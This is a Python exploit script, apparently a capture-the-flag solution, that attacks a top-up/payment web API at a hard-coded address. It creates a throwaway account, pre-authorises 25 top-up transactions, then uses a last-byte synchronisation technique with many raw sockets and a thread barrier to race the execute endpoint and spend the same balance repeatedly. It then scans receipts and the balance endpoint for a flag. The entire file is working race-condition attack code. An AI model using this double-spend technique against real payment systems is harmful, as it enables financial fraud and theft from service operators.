import json, random, socket, threading, time
from vbclient import VB
HOST="114.130.241.153"; PORT=9802; base="http://%s:%d"%(HOST,PORT)

vb=VB(base); vb.handshake()
u="sayf%d"%random.randint(100000,999999); em=u+"@t.local"; mob="01"+"".join(random.choice("0123456789") for _ in range(9))
vb.post('register',{'username':u,'email':em,'mobile':mob,'password':'Passw0rd123!'})
vb.post('login',{'email':em,'password':'Passw0rd123!'})
me=vb.get('profile')['profile']
print("start bal", me['balance'])
cookie='; '.join('%s=%s'%(c.name,c.value) for c in vb.cj)

N=25
tids=[]
for _ in range(N):
    i=vb.post('topup/initialize',{'account_no':me['account_no'],'account_id':me['account_id'],'mobile_no':me['mobile'],'amount':1000,'operator':'NIMBUS'})
    if i.get('transaction_id'): tids.append(i['transaction_id'])
print("preauthorized", len(tids))

def build(tid):
    body=vb.seal({'transaction_id':tid,'recharge_mobile_no':me['mobile']})
    req=("POST /api/topup/execute HTTP/1.1\r\nHost: %s:%d\r\nCookie: %s\r\n"
         "Content-Type: text/plain\r\nContent-Length: %d\r\nConnection: close\r\n\r\n"
         %(HOST,PORT,cookie,len(body)))+body
    return req.encode()

reqs={tid:build(tid) for tid in tids}
socks={}
for tid in tids:
    s=socket.create_connection((HOST,PORT),timeout=20); s.setsockopt(socket.IPPROTO_TCP,socket.TCP_NODELAY,1)
    socks[tid]=s
    data=reqs[tid]
    s.sendall(data[:-1])   # all but last byte
time.sleep(0.5)
resp={}
barrier=threading.Barrier(len(tids))
def fire(tid):
    s=socks[tid]; last=reqs[tid][-1:]
    barrier.wait()
    s.sendall(last)
    buf=b""
    try:
        while True:
            c=s.recv(65535)
            if not c: break
            buf+=c
            if len(buf)>4000: break
    except Exception: pass
    resp[tid]=buf
ts=[threading.Thread(target=fire,args=(t,)) for t in tids]
for t in ts: t.start()
for t in ts: t.join()

from collections import Counter
outs=[]
for tid,buf in resp.items():
    try:
        body=buf.split(b"\r\n\r\n",1)[1].decode(errors='replace').strip()
        j=vb.open(body) if body[:1]!='{' else json.loads(body)
        outs.append((j.get('status'),j.get('error')))
    except Exception as e:
        outs.append(('PARSE',str(e)[:30]))
print("outcomes", Counter(outs))
fin=vb.get('profile')['profile']['balance']
print("FINAL BAL", fin)
for t in vb.get('transactions?limit=100').get('transactions',[]):
    r=vb.get('transactions/'+t['transaction_ref']).get('receipt',{})
    if r.get('flag'): print("FLAG>>>", r['flag'])
# also check balance endpoint for flag now
x=vb.post('balance/check',{'account_no':me['account_no']})
print("balance/check:", json.dumps({k:x.get(k) for k in ('ok','balance','error','flag','message')}))
